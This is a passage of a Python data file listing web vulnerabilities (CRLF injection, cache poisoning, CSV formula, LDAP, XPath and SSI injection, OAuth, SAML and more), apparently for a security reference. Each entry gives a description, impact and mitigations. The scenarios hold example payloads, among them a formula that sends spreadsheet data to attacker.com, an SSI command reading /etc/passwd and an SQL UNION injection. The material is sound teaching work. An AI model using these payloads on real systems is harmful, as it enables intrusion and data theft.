VULNERABILITIES = [

    # ── CRLF / HTTP Response Splitting ────────────────────────────────────────
    {
        "slug": "crlf-injection",
        "title": "CRLF Injection / HTTP Response Splitting",
        "parent_slug": None,
        "category_slug": "web",
        "severity": "Medium",
        "platform_tags": ["web"],
        "tags": ["pentest", "bugbounty", "injection", "headers"],
        "description": (
            "CRLF (Carriage Return Line Feed) injection occurs when user-supplied data containing \\r\\n sequences "
            "is embedded into HTTP response headers without sanitisation. The injected line breaks allow an attacker "
            "to inject arbitrary HTTP headers or split the response into two separate HTTP responses. This enables "
            "header injection (Set-Cookie, Location), XSS via injected Content-Type headers, cache poisoning, "
            "and in older proxies, full HTTP response splitting to serve a malicious response to the victim."
        ),
        "impact": (
            "Header injection enables session fixation via injected Set-Cookie headers, open redirect via "
            "injected Location headers, XSS through injected Content-Type or body content, cache poisoning "
            "affecting multiple users, and SSRF in applications that use attacker-controlled values in outbound "
            "HTTP request headers."
        ),
        "mitigations": [
            "Strip or reject \\r and \\n characters from all user input before inserting into HTTP response headers.",
            "Use framework-level header setting APIs that automatically prevent CRLF injection.",
            "Apply URL encoding to user-supplied values before reflecting them in headers.",
            "Implement a WAF rule to detect %0d, %0a, %0D, %0A patterns in query parameters used in headers.",
            "Set a strict Content-Security-Policy to limit the impact of injected headers.",
        ],
        "cwe_ids": ["CWE-113", "CWE-93"],
        "owasp_refs": ["OWASP A03:2021 - Injection"],
        "cve_ids": [],
        "scenario": (
            "A redirect endpoint: /redirect?url=https://example.com sets Location: <url>. "
            "An attacker requests: /redirect?url=https://example.com%0d%0aSet-Cookie:session=attacker_value%3b%20HttpOnly "
            "— the injected Set-Cookie header fixes the victim's session to an attacker-known value."
        ),
        "references": ["https://owasp.org/www-community/attacks/HTTP_Response_Splitting"],
    },

    # ── Host Header Injection ──────────────────────────────────────────────────
    {
        "slug": "host-header-injection",
        "title": "HTTP Host Header Injection",
        "parent_slug": None,
        "category_slug": "web",
        "severity": "High",
        "platform_tags": ["web"],
        "tags": ["pentest", "bugbounty", "headers", "password-reset"],
        "description": (
            "Host Header Injection occurs when a web application uses the HTTP Host header to construct URLs, "
            "send emails, or make routing decisions without validating the header against an allowlist of "
            "permitted values. Attackers can supply a malicious Host header to poison password reset links "
            "(directing victims to attacker-controlled domains), trigger SSRF via header-based routing, "
            "poison web caches with malicious content, and bypass IP-based access controls."
        ),
        "impact": (
            "Password reset poisoning leading to account takeover, web cache poisoning affecting all users "
            "served from a poisoned cache entry, SSRF via internal routing based on the Host header, "
            "and bypassing access controls that rely on the Host value."
        ),
        "mitigations": [
            "Validate the Host header against a strict allowlist of legitimate application domains.",
            "Use hardcoded absolute URLs for password reset links and other security-sensitive links.",
            "Configure the web server to reject requests with unrecognised Host header values.",
            "Implement virtual host routing that explicitly rejects unknown Host values.",
            "Strip and ignore X-Forwarded-Host, X-Original-URL, and similar override headers unless explicitly required.",
        ],
        "cwe_ids": ["CWE-807", "CWE-116"],
        "owasp_refs": ["OWASP A05:2021 - Security Misconfiguration"],
        "cve_ids": [],
        "scenario": (
            "POST /forgot-password with Host: attacker.com generates the reset email containing: "
            "https://attacker.com/reset?token=abc123. The victim clicks the link, "
            "the token is sent to attacker.com, and the attacker resets the victim's password."
        ),
        "references": ["https://portswigger.net/web-security/host-header"],
    },

    # ── Web Cache Poisoning ───────────────────────────────────────────────────
    {
        "slug": "web-cache-poisoning",
        "title": "Web Cache Poisoning",
        "parent_slug": None,
        "category_slug": "web",
        "severity": "High",
        "platform_tags": ["web"],
        "tags": ["pentest", "bugbounty", "cache", "advanced"],
        "description": (
            "Web cache poisoning exploits discrepancies between which HTTP request headers are included in the "
            "cache key (keyed headers) and which are reflected in responses (unkeyed headers). By injecting "
            "a malicious payload via an unkeyed header (X-Forwarded-Host, X-Forwarded-Scheme, X-Original-URL), "
            "an attacker can poison a cached response that is subsequently served to other users. The attacker's "
            "payload executes in the context of every user who receives the poisoned cached response."
        ),
        "impact": (
            "XSS delivered to all users receiving a poisoned cache entry, open redirect affecting all users, "
            "denial of service via cached error responses, and delivery of attacker-controlled content to "
            "a large number of victims from a single request."
        ),
        "mitigations": [
            "Ensure all headers that influence response content are included in the cache key.",
            "Disable or neutralise support for unneeded unkeyed headers at the CDN/cache layer.",
            "Validate and sanitise all HTTP headers before reflecting them in responses.",
            "Use Vary headers to ensure cache differentiation on all user-influencing request attributes.",
            "Audit cache configuration with tools like Param Miner to identify unkeyed inputs.",
        ],
        "cwe_ids": ["CWE-444", "CWE-16"],
        "owasp_refs": ["OWASP A05:2021 - Security Misconfiguration"],
        "cve_ids": [],
        "scenario": (
            "A CDN caches responses based on URL path only. The app reflects X-Forwarded-Host in script src tags. "
            "An attacker requests /static/app.js with X-Forwarded-Host: attacker.com — "
            "the response with <script src='//attacker.com/malicious.js'> gets cached and "
            "served to all subsequent users loading the page."
        ),
        "references": ["https://portswigger.net/research/practical-web-cache-poisoning"],
    },

    # ── Web Cache Deception ──────────────────────────────────────────────────
    {
        "slug": "web-cache-deception",
        "title": "Web Cache Deception",
        "parent_slug": None,
        "category_slug": "web",
        "severity": "High",
        "platform_tags": ["web"],
        "tags": ["pentest", "bugbounty", "cache"],
        "description": (
            "Web cache deception tricks a caching proxy into storing a private, authenticated response as a "
            "publicly cacheable static file. The attacker sends a victim a link such as "
            "/account/profile/nonexistent.css — the application ignores the non-existent path suffix and "
            "returns the user's authenticated profile page, while the caching layer sees a .css extension "
            "and caches the response as public. The attacker then requests the same URL unauthenticated "
            "and receives the victim's cached private data."
        ),
        "impact": (
            "Exposure of authenticated private data — account details, PII, financial information, and "
            "session-specific content — to unauthenticated attackers via publicly cached responses."
        ),
        "mitigations": [
            "Set Cache-Control: no-store on all authenticated and private responses.",
            "Configure caching rules based on response headers, not request URL file extensions.",
            "Validate that the requested path matches an existing resource before serving authenticated content.",
            "Apply Vary: Cookie on authenticated responses to prevent cross-user cache sharing.",
            "Test for cache deception by appending static extensions to authenticated endpoints.",
        ],
        "cwe_ids": ["CWE-524"],
        "owasp_refs": ["OWASP A05:2021 - Security Misconfiguration"],
        "cve_ids": [],
        "scenario": (
            "An attacker sends victim@example.com the link: https://bank.com/account/details/x.css. "
            "The app returns the victim's account page (ignoring .css). The CDN caches it as a static file. "
            "The attacker visits /account/details/x.css unauthenticated and receives the victim's account data."
        ),
        "references": ["https://portswigger.net/research/web-cache-deception"],
    },

    # ── DOM Clobbering ────────────────────────────────────────────────────────
    {
        "slug": "dom-clobbering",
        "title": "DOM Clobbering",
        "parent_slug": None,
        "category_slug": "web",
        "severity": "Medium",
        "platform_tags": ["web"],
        "tags": ["pentest", "bugbounty", "dom", "javascript", "advanced"],
        "description": (
            "DOM clobbering is a technique that exploits the browser's legacy behaviour of exposing named HTML "
            "elements (via id or name attributes) as properties of the global window object and the document "
            "object. When JavaScript reads a global variable that an attacker can influence through HTML injection "
            "(but not script injection), the attacker can 'clobber' that variable by injecting a named HTML "
            "element. This can bypass DOMPurify-sanitised content restrictions by overwriting references "
            "used in security decisions."
        ),
        "impact": (
            "Bypassing sanitiser-based XSS protections, overwriting JavaScript configuration objects with "
            "attacker-controlled values, and achieving XSS in applications that allow limited HTML injection "
            "but not script injection — specifically in contexts using DOMPurify without the SANITIZE_DOM option."
        ),
        "mitigations": [
            "Enable DOMPurify's SANITIZE_DOM option to prevent DOM clobbering attacks.",
            "Avoid relying on global variables that can be clobbered by DOM elements with matching names/IDs.",
            "Use strict JavaScript modes and avoid treating DOM properties as trusted application state.",
            "Apply HTML attribute restrictions that prevent id and name attributes on injected content.",
            "Test for DOM clobbering using specialised tools like DOM Invader.",
        ],
        "cwe_ids": ["CWE-79", "CWE-1321"],
        "owasp_refs": ["OWASP A03:2021 - Injection"],
        "cve_ids": [],
        "scenario": (
            "An app uses: var config = window.config || defaultConfig; and allows HTML injection. "
            "An attacker injects: <a id=config><a id=config name=transport href=javascript:alert(1)>. "
            "window.config is now the DOM element, and config.transport.href is the javascript: URL, "
            "triggering XSS when the application accesses config.transport."
        ),
        "references": ["https://portswigger.net/research/dom-clobbering-strikes-back"],
    },

    # ── Client-Side Template Injection ────────────────────────────────────────
    {
        "slug": "client-side-template-injection",
        "title": "Client-Side Template Injection (AngularJS)",
        "parent_slug": None,
        "category_slug": "web",
        "severity": "High",
        "platform_tags": ["web"],
        "tags": ["pentest", "bugbounty", "angularjs", "template-injection", "csti"],
        "description": (
            "Client-Side Template Injection (CSTI) occurs when user input is rendered inside AngularJS (or similar "
            "client-side template engine) expression contexts using {{ }} delimiters. AngularJS evaluates these "
            "expressions as JavaScript in a sandboxed context. Attackers inject template expressions that escape "
            "the AngularJS sandbox and execute arbitrary JavaScript. This vulnerability is particularly relevant "
            "on older AngularJS (1.x) applications and has historically been used to bypass CSP."
        ),
        "impact": (
            "Full client-side JavaScript execution via template expression evaluation, CSP bypass in AngularJS "
            "1.x applications (as Angular compiles expressions as JavaScript without script-src violations), "
            "session hijacking, and stored XSS persistence if the template injection payload is stored."
        ),
        "mitigations": [
            "Upgrade to Angular 2+ which removed the vulnerable $eval sandbox mechanism entirely.",
            "Sanitise user input to prevent {{ }} template delimiters from being reflected in AngularJS-compiled HTML.",
            "Use ng-non-bindable on elements displaying user content to prevent Angular expression evaluation.",
            "Apply strict CSP with 'require-trusted-types-for script' as a defence-in-depth measure.",
            "Audit all AngularJS templates for unsanitised user data interpolation.",
        ],
        "cwe_ids": ["CWE-79", "CWE-94"],
        "owasp_refs": ["OWASP A03:2021 - Injection"],
        "cve_ids": [],
        "scenario": (
            "A search page reflects the query in: <h1>Results for: {{searchQuery}}</h1>. "
            "AngularJS evaluates {{searchQuery}} as a template expression. "
            "An attacker submits: {{constructor.constructor('alert(1)')()}} and the expression "
            "is evaluated as JavaScript, executing alert(1) via the AngularJS sandbox escape."
        ),
        "references": ["https://portswigger.net/research/xss-without-html-client-side-template-injection-with-angularjs"],
    },

    # ── JSONP Injection ───────────────────────────────────────────────────────
    {
        "slug": "jsonp-injection",
        "title": "JSONP Callback Injection",
        "parent_slug": None,
        "category_slug": "web",
        "severity": "Medium",
        "platform_tags": ["web", "api"],
        "tags": ["pentest", "bugbounty", "jsonp", "json", "xss"],
        "description": (
            "JSONP (JSON with Padding) is a legacy technique for cross-origin data retrieval that wraps JSON data "
            "in a callback function specified by the caller. When the callback parameter is not validated, "
            "an attacker can inject arbitrary JavaScript as the callback name, effectively achieving reflected "
            "XSS via the JSONP endpoint. The vulnerability is exploitable because the browser executes JSONP "
            "responses as JavaScript when loaded via a <script> tag from a third-party page."
        ),
        "impact": (
            "Reflected XSS via callback parameter injection, cross-origin data exfiltration from authenticated "
            "JSONP endpoints (since cookies are sent with <script> tag loads), and account takeover in "
            "applications using JSONP for authenticated API calls."
        ),
        "mitigations": [
            "Migrate from JSONP to CORS-based JSON APIs — JSONP is a legacy pattern with inherent security limitations.",
            "If JSONP must remain, validate callback names against a strict allowlist (alphanumeric only, no special chars).",
            "Set Content-Type: application/javascript on JSONP responses, not text/html.",
            "Require authentication (cookie check) before returning sensitive data via JSONP.",
            "Implement CSRF protection on JSONP endpoints using a custom request header that simple cross-origin requests cannot set.",
        ],
        "cwe_ids": ["CWE-79", "CWE-346"],
        "owasp_refs": ["OWASP A03:2021 - Injection"],
        "cve_ids": [],
        "scenario": (
            "An API endpoint: /api/user?callback=handleUser returns handleUser({...user data...}). "
            "An attacker crafts: /api/user?callback=alert(document.cookie)// "
            "The response: alert(document.cookie)//{...} executes the attacker's JavaScript in the victim's browser."
        ),
        "references": ["https://owasp.org/www-community/attacks/JSONP_Hijacking"],
    },

    # ── CSV/Formula Injection ─────────────────────────────────────────────────
    {
        "slug": "csv-formula-injection",
        "title": "CSV / Formula Injection",
        "parent_slug": None,
        "category_slug": "web",
        "severity": "Medium",
        "platform_tags": ["web", "api"],
        "tags": ["pentest", "bugbounty", "injection", "csv", "excel"],
        "description": (
            "CSV injection (Formula Injection) occurs when user-supplied data containing spreadsheet formula "
            "characters (=, +, -, @) is included in exported CSV files without sanitisation. When a victim "
            "opens the CSV in a spreadsheet application (Excel, LibreOffice), the injected formulas execute "
            "in the context of the victim's machine. Payloads can exfiltrate data via DDE (Dynamic Data Exchange), "
            "execute commands via =CMD(), or make external network requests to steal NTLM hashes on Windows."
        ),
        "impact": (
            "Remote code execution on the victim's machine when they open a poisoned CSV export, "
            "NTLM credential theft via injected UNC path requests (=HYPERLINK(\"\\\\\\\\attacker\\\\share\")), "
            "exfiltration of spreadsheet data to external servers, and potential lateral movement from "
            "a compromised business workstation."
        ),
        "mitigations": [
            "Prefix all cells containing user data with a single quote (') to prevent formula evaluation.",
            "Escape leading formula characters (=, +, -, @, TAB, CR) by prepending a tab or single quote.",
            "Use a secure CSV library that automatically sanitises cell values against formula injection.",
            "Warn users when opening CSV files containing potential formulas (Excel's built-in warning).",
            "Restrict CSV exports to authenticated users and log export events for audit purposes.",
        ],
        "cwe_ids": ["CWE-1236"],
        "owasp_refs": ["OWASP A03:2021 - Injection"],
        "cve_ids": [],
        "scenario": (
            "A user registers with name: =HYPERLINK(\"http://attacker.com/?\", CONCATENATE(A1,B1,C1)) "
            "An admin exports user list to CSV. Upon opening in Excel, the formula executes, "
            "sending the spreadsheet's contents (other users' data) to the attacker's server."
        ),
        "references": ["https://owasp.org/www-community/attacks/CSV_Injection"],
    },

    # ── LDAP Injection ────────────────────────────────────────────────────────
    {
        "slug": "ldap-injection",
        "title": "LDAP Injection",
        "parent_slug": None,
        "category_slug": "web",
        "severity": "High",
        "platform_tags": ["web", "api"],
        "tags": ["owasp", "pentest", "injection", "ldap", "directory"],
        "description": (
            "LDAP injection occurs when user-supplied input is incorporated into LDAP queries without proper "
            "sanitisation or parameterisation. An attacker can modify LDAP filter logic by injecting special "
            "characters (*, (, ), \\, NULL) to bypass authentication, enumerate directory objects, extract "
            "sensitive attributes, or gain unauthorised access to directory-protected resources. LDAP injection "
            "commonly affects enterprise applications integrated with Active Directory or LDAP directories."
        ),
        "impact": (
            "Authentication bypass (injecting *)(*)(| to make filters always true), enumeration of "
            "all directory entries including usernames and attributes, extraction of password hashes or "
            "cleartext passwords stored in LDAP attributes, and gaining administrative access to "
            "directory-protected applications."
        ),
        "mitigations": [
            "Use parameterised LDAP APIs (LdapConnection with parameterised filters) rather than string concatenation.",
            "Escape all user input using LDAP-specific escaping (RFC 4515) before incorporating into filters.",
            "Apply input validation rejecting LDAP special characters: *, (, ), \\, NUL, /, \\0.",
            "Use least-privilege LDAP bind accounts with read-only access to required attributes only.",
            "Implement LDAP query allow-listing — define permitted filter templates and reject deviations.",
        ],
        "cwe_ids": ["CWE-90"],
        "owasp_refs": ["OWASP A03:2021 - Injection"],
        "cve_ids": [],
        "scenario": (
            "A login form builds: (&(uid=<username>)(password=<password>)). "
            "An attacker submits username=admin)(&) and any password. "
            "The filter becomes: (&(uid=admin)(&)(password=x)) — the (&) always evaluates to true, "
            "granting authentication as admin without the correct password."
        ),
        "references": ["https://owasp.org/www-community/attacks/LDAP_Injection"],
    },

    # ── XPath Injection ───────────────────────────────────────────────────────
    {
        "slug": "xpath-injection",
        "title": "XPath Injection",
        "parent_slug": None,
        "category_slug": "web",
        "severity": "High",
        "platform_tags": ["web", "api"],
        "tags": ["pentest", "injection", "xml", "xpath"],
        "description": (
            "XPath injection occurs when user-controlled input is incorporated into XPath queries used to "
            "extract data from XML documents without sanitisation. Similar to SQL injection but targeting "
            "XML data stores, an attacker can modify XPath query logic to bypass authentication, extract "
            "data from unauthorised XML nodes, and enumerate entire XML document structures. XPath injection "
            "is commonly found in applications using XML for data storage, configuration, or SAML processing."
        ),
        "impact": (
            "Authentication bypass by manipulating login XPath filters, exfiltration of complete XML document "
            "contents including credentials and sensitive configuration data, and extraction of attribute "
            "values from XML nodes the attacker is not authorised to access."
        ),
        "mitigations": [
            "Use parameterised XPath queries (XPath variables) rather than string concatenation.",
            "Escape XPath special characters from user input before embedding in queries.",
            "Validate input against an allowlist of permitted characters for each field type.",
            "Use a dedicated XML processing library with XPath injection protection.",
            "Prefer JSON over XML for data storage where possible to eliminate XPath attack surface.",
        ],
        "cwe_ids": ["CWE-643"],
        "owasp_refs": ["OWASP A03:2021 - Injection"],
        "cve_ids": [],
        "scenario": (
            "A login query: //users/user[username/text()='<user>' and password/text()='<pass>']. "
            "Injecting: admin' or '1'='1 as username makes the query: "
            "//users/user[username/text()='admin' or '1'='1' and password/text()='x'] — "
            "always true, bypassing authentication."
        ),
        "references": ["https://owasp.org/www-community/attacks/XPATH_Injection"],
    },

    # ── HTML Injection ────────────────────────────────────────────────────────
    {
        "slug": "html-injection",
        "title": "HTML Injection",
        "parent_slug": None,
        "category_slug": "web",
        "severity": "Medium",
        "platform_tags": ["web"],
        "tags": ["pentest", "bugbounty", "injection"],
        "description": (
            "HTML injection occurs when user-supplied input is rendered as HTML in the browser without being "
            "treated as script, but still interpreted as markup. Unlike XSS, HTML injection does not execute "
            "JavaScript but allows the attacker to inject arbitrary HTML elements — forms, images, links, iframes — "
            "that can be used for phishing, UI redressing, defacement, and in some cases Dangling Markup injection "
            "to exfiltrate data. The distinction from XSS is context-dependent; some sanitisers block script but "
            "allow arbitrary HTML."
        ),
        "impact": (
            "Phishing via injected fake login forms, UI defacement, dangling markup data exfiltration, "
            "clickjacking via injected iframes, and content spoofing that misleads users into taking "
            "unintended actions."
        ),
        "mitigations": [
            "Apply HTML entity encoding to all user-controlled output rendered in HTML context.",
            "Use a strict HTML sanitiser allowlist that permits only safe tags (b, i, p) if HTML is required.",
            "Implement Content Security Policy to restrict navigation and form submission targets.",
            "Avoid rendering user content as HTML where plain text is sufficient.",
            "Use template engines with auto-escaping enabled by default.",
        ],
        "cwe_ids": ["CWE-80"],
        "owasp_refs": ["OWASP A03:2021 - Injection"],
        "cve_ids": [],
        "scenario": (
            "A profile bio renders user text as HTML. An attacker sets their bio to: "
            "<form action='https://attacker.com/steal' method='POST'><input name='victim_data'> "
            "Other users viewing the profile see a fake form overlaid on the page."
        ),
        "references": ["https://owasp.org/www-community/attacks/HTML_Injection"],
    },

    # ── Server-Side Includes Injection ────────────────────────────────────────
    {
        "slug": "ssi-injection",
        "title": "Server-Side Includes (SSI) Injection",
        "parent_slug": None,
        "category_slug": "web",
        "severity": "High",
        "platform_tags": ["web"],
        "tags": ["pentest", "rce", "injection"],
        "description": (
            "Server-Side Includes (SSI) injection occurs when user input is embedded in server-parsed HTML pages "
            "without sanitisation, allowing injection of SSI directives. When the web server (Apache, Nginx with "
            "SSI module) processes the page, injected directives like <!--#exec cmd='id'--> are executed on the "
            "server. SSI is a legacy feature found on older web servers and certain shared hosting environments "
            "where .shtml files are processed with SSI enabled."
        ),
        "impact": (
            "Remote code execution via <!--#exec cmd=''--> directive, reading arbitrary files via "
            "<!--#include file=''--> directive, and server-side information disclosure of environment "
            "variables and system information."
        ),
        "mitigations": [
            "Disable SSI processing unless explicitly required — remove the SSI module or disable it per-directory.",
            "Sanitise user input to remove <!-- and --> characters before including in SSI-parsed pages.",
            "Restrict SSI execution to specific IP ranges or authenticated users if it must remain enabled.",
            "Use a modern web framework instead of SSI-parsed HTML pages.",
            "Run the web server process with minimal OS privileges to limit RCE impact.",
        ],
        "cwe_ids": ["CWE-97"],
        "owasp_refs": ["OWASP A03:2021 - Injection"],
        "cve_ids": [],
        "scenario": (
            "A guestbook application stores entries and displays them on an SSI-parsed .shtml page. "
            "An attacker posts: <!--#exec cmd='cat /etc/passwd'--> "
            "The server parses the SSI directive and executes the command, embedding the output in the page."
        ),
        "references": ["https://owasp.org/www-community/attacks/Server-Side_Includes_(SSI)_Injection"],
    },

    # ── OAuth Vulnerabilities ─────────────────────────────────────────────────
    {
        "slug": "oauth-redirect-uri-bypass",
        "title": "OAuth Redirect URI Manipulation",
        "parent_slug": None,
        "category_slug": "web",
        "severity": "Critical",
        "platform_tags": ["web", "api"],
        "tags": ["pentest", "bugbounty", "oauth", "authentication", "account-takeover"],
        "description": (
            "OAuth redirect URI manipulation exploits flaws in the OAuth server's redirect URI validation to "
            "redirect authorization codes or access tokens to attacker-controlled URIs. Bypass techniques include: "
            "path traversal in the URI (https://legit.com/../attacker.com), subdomain matching flaws "
            "(attacker-legit.com), open redirect chains (https://legit.com/redirect?url=https://attacker.com), "
            "and wildcard URI registrations. Once an authorization code is intercepted, the attacker exchanges "
            "it for an access token and hijacks the victim's account."
        ),
        "impact": (
            "Full account takeover via stolen OAuth authorization codes. The attacker gains the same access "
            "as the victim on the resource server (email, contacts, profile, cloud storage), and in "
            "OAuth-based SSO scenarios, access to all services the victim's identity is federated to."
        ),
        "mitigations": [
            "Enforce exact redirect URI matching — never accept partial matches, wildcards, or path prefix matching.",
            "Validate redirect URIs against a pre-registered, exact allowlist on every authorization request.",
            "Use PKCE (Proof Key for Code Exchange) to bind authorization codes to the original requesting client.",
            "Apply state parameter CSRF protection — validate the state value on callback.",
            "Reject authorization requests with redirect URIs not matching the registered exact URI.",
        ],
        "cwe_ids": ["CWE-601", "CWE-346"],
        "owasp_refs": ["OWASP A07:2021 - Identification and Authentication Failures"],
        "cve_ids": [],
        "scenario": (
            "An OAuth server validates that redirect_uri starts with https://app.victim.com. "
            "An attacker registers: redirect_uri=https://app.victim.com.attacker.com — "
            "the prefix check passes. The authorization code is sent to attacker.com "
            "and exchanged for an access token, compromising the victim's account."
        ),
        "references": ["https://portswigger.net/web-security/oauth"],
    },
    {
        "slug": "saml-xml-signature-wrapping",
        "title": "SAML XML Signature Wrapping (XSW)",
        "parent_slug": None,
        "category_slug": "web",
        "severity": "Critical",
        "platform_tags": ["web", "api"],
        "tags": ["pentest", "saml", "sso", "authentication", "account-takeover"],
        "description": (
            "XML Signature Wrapping (XSW) attacks exploit SAML assertion processing logic by injecting a "
            "malicious XML element that is processed for identity claims while the legitimate signed element "
            "remains intact for signature validation. The attacker intercepts a valid SAML assertion, duplicates "
            "the signed element, modifies the assertion body (e.g., changes the username to admin), and wraps "
            "the signed copy elsewhere in the document. The signature validates against the original signed "
            "element, but the application reads identity from the attacker-modified element."
        ),
        "impact": (
            "Authentication bypass and privilege escalation in SAML-based SSO — an attacker with any valid "
            "SAML assertion can forge assertions claiming any user identity, including administrator accounts, "
            "achieving complete account takeover across all SAML-protected services."
        ),
        "mitigations": [
            "Process only the XML element that is cryptographically signed — validate that the element processed for claims is the signed element.",
            "Use a battle-tested SAML library (OneLogin, python3-saml) that handles XSW protection.",
            "Avoid custom SAML parsing — parsing XML signatures correctly is notoriously difficult.",
            "Validate assertion schema and reject documents containing unexpected duplicate elements.",
            "Keep SAML libraries updated — XSW vulnerabilities are periodically discovered in popular libraries.",
        ],
        "cwe_ids": ["CWE-347", "CWE-290"],
        "owasp_refs": ["OWASP A07:2021 - Identification and Authentication Failures"],
        "cve_ids": ["CVE-2022-21663"],
        "scenario": (
            "An attacker holds a valid SAML assertion for user 'attacker@corp.com'. "
            "They duplicate the signed assertion, modify the clone to claim username 'admin@corp.com', "
            "and insert the legitimate signed assertion as a sibling. "
            "The SP validates the signature (passes), reads identity from the unsigneds clone — admin access granted."
        ),
        "references": ["https://research.aurainfosec.io/bypassing-saml20-SSO"],
    },

    # ── WebSocket Hijacking ───────────────────────────────────────────────────
    {
        "slug": "websocket-hijacking",
        "title": "Cross-Site WebSocket Hijacking (CSWSH)",
        "parent_slug": None,
        "category_slug": "web",
        "severity": "High",
        "platform_tags": ["web"],
        "tags": ["pentest", "bugbounty", "websocket", "csrf"],
        "description": (
            "Cross-Site WebSocket Hijacking is a CSRF-like vulnerability affecting WebSocket handshakes. "
            "When a WebSocket server authenticates using cookies (sent automatically by the browser) without "
            "validating the Origin header, a malicious third-party website can initiate a WebSocket connection "
            "to the victim server — with the victim's cookies automatically attached. The attacker controls "
            "the WebSocket connection, can send messages as the victim, and read all server responses "
            "through a cross-origin JavaScript connection."
        ),
        "impact": (
            "Full read/write access to the WebSocket communication channel as the authenticated victim — "
            "sending arbitrary messages, reading all real-time data delivered via WebSocket, and performing "
            "any action available via the WebSocket protocol (chat messages, trading actions, game moves) "
            "without the victim's consent."
        ),
        "mitigations": [
            "Validate the Origin header on WebSocket upgrade requests — reject origins not in the allowlist.",
            "Implement CSRF tokens in WebSocket handshake requests as an additional verification.",
            "Use application-level authentication tokens in WebSocket messages rather than relying solely on cookies.",
            "Set SameSite=Strict on session cookies to prevent cross-site cookie transmission in WebSocket handshakes.",
            "Implement per-session WebSocket tokens exchanged after initial HTTP authentication.",
        ],
        "cwe_ids": ["CWE-346", "CWE-352"],
        "owasp_refs": ["OWASP A01:2021 - Broken Access Control"],
        "cve_ids": [],
        "scenario": (
            "A trading platform uses WebSocket for real-time trades, authenticated via session cookie. "
            "A malicious page runs: var ws = new WebSocket('wss://trading.com/ws'). "
            "The browser sends the session cookie in the upgrade request. "
            "The server accepts it — the attacker controls the victim's trading WebSocket connection."
        ),
        "references": ["https://portswigger.net/web-security/websockets/cross-site-websocket-hijacking"],
    },

    # ── Session Fixation ──────────────────────────────────────────────────────
    {
        "slug": "session-fixation",
        "title": "Session Fixation",
        "parent_slug": None,
        "category_slug": "web",
        "severity": "High",
        "platform_tags": ["web"],
        "tags": ["pentest", "bugbounty", "session-management"],
        "description": (
            "Session fixation occurs when a web application fails to issue a new session token upon successful "
            "authentication, allowing the pre-authentication session token to remain valid and become the "
            "authenticated session. An attacker who can set or predict a victim's session token before login "
            "(via XSS, CRLF injection, URL parameter session tokens, or a known default) can hijack the "
            "authenticated session immediately after the victim logs in."
        ),
        "impact": (
            "Full authenticated session hijacking without needing to steal the token — the attacker fixes "
            "the token before authentication and uses the same known token after the victim logs in. "
            "This bypasses secure-channel session theft defences."
        ),
        "mitigations": [
            "Generate a new, cryptographically random session token upon every authentication event — invalidate the pre-auth token.",
            "Never accept session tokens from URL parameters — use only HttpOnly cookies.",
            "Set the HttpOnly and Secure flags on session cookies to prevent client-side access.",
            "Implement session binding to IP address or User-Agent for sensitive applications.",
            "Regenerate the session token on privilege level changes, not just at login.",
        ],
        "cwe_ids": ["CWE-384"],
        "owasp_refs": ["OWASP A07:2021 - Identification and Authentication Failures"],
        "cve_ids": [],
        "scenario": (
            "A PHP app accepts the session ID from a URL parameter: /login?PHPSESSID=known_id. "
            "An attacker sends the victim: https://app.com/login?PHPSESSID=attacker_known_id. "
            "The victim logs in — the session is elevated but keeps the attacker's known token. "
            "The attacker uses the same known token to access the authenticated session."
        ),
        "references": ["https://owasp.org/www-community/attacks/Session_fixation"],
    },

    # ── Cookie Misconfiguration ───────────────────────────────────────────────
    {
        "slug": "cookie-misconfiguration",
        "title": "Insecure Cookie Configuration",
        "parent_slug": None,
        "category_slug": "web",
        "severity": "Medium",
        "platform_tags": ["web"],
        "tags": ["pentest", "bugbounty", "cookies", "session-management"],
        "description": (
            "Session and authentication cookies without proper security attributes are vulnerable to theft "
            "and misuse. The HttpOnly flag prevents JavaScript access (XSS theft). The Secure flag ensures "
            "transmission only over HTTPS (SSL stripping). SameSite=Strict/Lax prevents CSRF. Without the "
            "Domain and Path attributes, cookies may be sent to unintended subdomains or paths. Overly broad "
            "cookie scopes (e.g., Domain=.example.com) allow subdomain-compromised applications to steal "
            "parent domain cookies."
        ),
        "impact": (
            "Session tokens without HttpOnly can be stolen via XSS. Cookies without Secure can be intercepted "
            "via SSL stripping attacks. Overly broad domain scope allows subdomain takeover to steal parent "
            "domain session cookies. Missing SameSite enables CSRF attacks."
        ),
        "mitigations": [
            "Set HttpOnly flag on all session and authentication cookies to prevent JavaScript access.",
            "Set Secure flag to ensure cookies are only transmitted over HTTPS.",
            "Set SameSite=Strict (or Lax for cross-site navigation) to prevent CSRF.",
            "Avoid setting Domain attribute unless cross-subdomain sharing is required — default scoping is safer.",
            "Use the __Host- prefix for the most restrictive cookie binding (requires Secure, no Domain, Path=/).",
        ],
        "cwe_ids": ["CWE-614", "CWE-1004", "CWE-1275"],
        "owasp_refs": ["OWASP A05:2021 - Security Misconfiguration"],
        "cve_ids": [],
        "scenario": None,
        "references": ["https://cheatsheetseries.owasp.org/cheatsheets/Session_Management_Cheat_Sheet.html"],
    },

    # ── HTTP Parameter Pollution ──────────────────────────────────────────────
    {
        "slug": "http-parameter-pollution",
        "title": "HTTP Parameter Pollution (HPP)",
        "parent_slug": None,
        "category_slug": "web",
        "severity": "Medium",
        "platform_tags": ["web", "api"],
        "tags": ["pentest", "bugbounty", "injection", "bypass"],
        "description": (
            "HTTP Parameter Pollution (HPP) exploits the inconsistent handling of duplicate query parameters "
            "across web servers, frameworks, and WAFs. When a request contains multiple values for the same "
            "parameter (?id=1&id=2), different components parse and process the values differently — some use "
            "the first value, some use the last, some concatenate them. Attackers exploit these discrepancies "
            "to bypass WAF rules (WAF sees safe value, application uses malicious duplicate), override "
            "server-side logic, and manipulate backend application behaviour."
        ),
        "impact": (
            "WAF/security filter bypass — the security layer sees a benign first parameter while the application "
            "processes the malicious second parameter, enabling injection attacks that would otherwise be blocked. "
            "Also enables overriding of server-side parameters and manipulation of OAuth flows."
        ),
        "mitigations": [
            "Define and enforce explicit behaviour for duplicate parameters — always use the first or last value consistently.",
            "Validate that no parameter appears more than once in security-sensitive contexts.",
            "Ensure WAF and application server parse parameters identically.",
            "Apply input validation after parameter parsing to catch all supplied values.",
            "Test all endpoints with duplicate parameters during security assessments.",
        ],
        "cwe_ids": ["CWE-235"],
        "owasp_refs": ["OWASP A03:2021 - Injection"],
        "cve_ids": [],
        "scenario": (
            "A WAF checks: ?id=1 (safe), allows the request. "
            "But request is: ?id=1&id=1 UNION SELECT password FROM users-- "
            "PHP's $_GET['id'] returns the last value — the SQLi payload — while the WAF checked the first. "
            "SQL injection bypasses the WAF."
        ),
